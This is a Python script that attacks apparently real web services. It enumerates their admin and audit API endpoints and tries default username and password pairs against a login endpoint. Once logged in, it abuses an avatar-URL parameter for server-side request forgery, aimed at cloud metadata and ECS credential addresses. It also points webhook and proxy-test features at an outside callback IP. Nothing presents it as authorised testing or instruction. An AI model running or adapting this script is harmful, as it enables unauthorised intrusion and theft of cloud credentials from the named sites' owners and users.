#!/usr/bin/env python3
import json, time, urllib.request, urllib.error, urllib.parse, datetime, http.cookiejar

BASE = "https://richguyone.com"
HUB = "http://176.53.158.34"
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"

def req(url, method="GET", body=None, headers=None, timeout=25, opener=None):
    h = {"User-Agent": UA, "Accept": "*/*"}
    if headers: h.update(headers)
    data = None
    if body is not None:
        data = json.dumps(body).encode()
        h.setdefault("Content-Type", "application/json")
    r = urllib.request.Request(url, data=data, method=method, headers=h)
    t0 = time.time()
    try:
        if opener:
            resp = opener.open(r, timeout=timeout)
        else:
            resp = urllib.request.urlopen(r, timeout=timeout)
        b = resp.read(60000)
        return resp.status, round(time.time()-t0, 2), resp.headers.get("Content-Type"), b[:800].decode("utf-8", "replace"), resp.headers
    except urllib.error.HTTPError as e:
        b = e.read(60000)
        return e.code, round(time.time()-t0, 2), e.headers.get("Content-Type"), b[:800].decode("utf-8", "replace"), e.headers
    except Exception as e:
        return 0, round(time.time()-t0, 2), "", repr(e)[:300], {}

def show(name, res):
    st, dt, ct, b, hd = res
    print(f"{name} | {st} | {dt}s | {ct} | {b.replace(chr(10),' ')[:500]}", flush=True)

print("START", datetime.datetime.now(datetime.timezone.utc).isoformat(), flush=True)
ORIG = {"Origin": BASE, "Referer": BASE + "/"}

show("hubtest", req(HUB + "/api/x/245883-runnertest"))

for p in ["/api/users", "/api/tickets/public", "/api/announcement", "/api/task-pricing", "/api/presence",
          "/api/supply-tasks", "/api/task-channels", "/api/upload-control", "/api/portal", "/api/audit",
          "/api/admin-usage-report", "/api/supplier-usage-logs", "/api/task-settlements", "/api/totp", "/api/chat"]:
    show("anon" + p, req(BASE + p))

cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
creds = [("admin", "admin"), ("admin", "123456"), ("admin", "richguyone"), ("admin", "admin123"),
         ("ops_sync_bot", "richguyone"), ("admin", "richguyone.com"), ("admin", "admin@123")]
logged = False
for u, p in creds:
    st, dt, ct, b, hd = req(BASE + "/api/auth", "POST", {"username": u, "password": p}, ORIG, opener=op)
    print(f"login {u}/{p} | {st} | {dt}s | {b[:200].replace(chr(10),' ')} | cookies={[c.name for c in cj]}", flush=True)
    if st == 200:
        logged = True
        break
    if st == 429:
        break
    time.sleep(1.0)

if logged:
    print("LOGGED IN cookies:", [(c.name, c.domain) for c in cj], flush=True)
    show("me", req(BASE + "/api/auth", opener=op))
    show("avatar_hub", req(BASE + "/api/avatar?u=" + urllib.parse.quote(HUB + "/api/x/245883-av1", safe="") + "&v=1", opener=op))
    show("avatar_ecs", req(BASE + "/api/avatar?u=" + urllib.parse.quote("http://169.254.170.2/v2/credentials", safe="") + "&v=1", opener=op))
    show("avatar_meta", req(BASE + "/api/avatar?u=" + urllib.parse.quote("http://169.254.169.254/latest/meta-data/", safe="") + "&v=1", opener=op))
    show("webhook_feishu", req(BASE + "/api/kvtgemeni/google/webhook-test", "POST",
        {"taskId": "kvtgemeni", "platform": "feishu", "webhookUrl": HUB + "/api/x/245883-wh1", "chatId": "", "secret": "", "keyword": ""}, ORIG, opener=op))
    show("proxy_test", req(BASE + "/api/kvtgemeni/google/proxy-test", "POST",
        {"taskId": "kvtgemeni", "protocol": "http", "proxyUrl": HUB + ":80"}, ORIG, opener=op))
    show("azure_test_proxy", req(BASE + "/api/azure-auto-provision", "POST",
        {"action": "test_proxy", "proxy": HUB + ":80"}, ORIG, opener=op))
else:
    print("NOT LOGGED IN", flush=True)

for p in ["/", "/api/health", "/api/turnstile-config", "/api/announcement/latest", "/api/me", "/api/domains",
          "/api/api-tokens", "/api/accounts", "/api/managers", "/api/billing-accounts", "/api/bgg-admin-settings",
          "/api/audit-logs", "/api/gemini-test", "/api/auth/google/url", "/api/usage/sync", "/api/projects"]:
    show("hotkey" + p, req("https://g.hotkey.top" + p))

for p in ["/api/auth/me", "/api/user/oauth/url", "/api/user/dashboard", "/api/supplier/accounts"]:
    show("1keys" + p, req("https://1keys.ai" + p))

print("END", datetime.datetime.now(datetime.timezone.utc).isoformat(), flush=True)
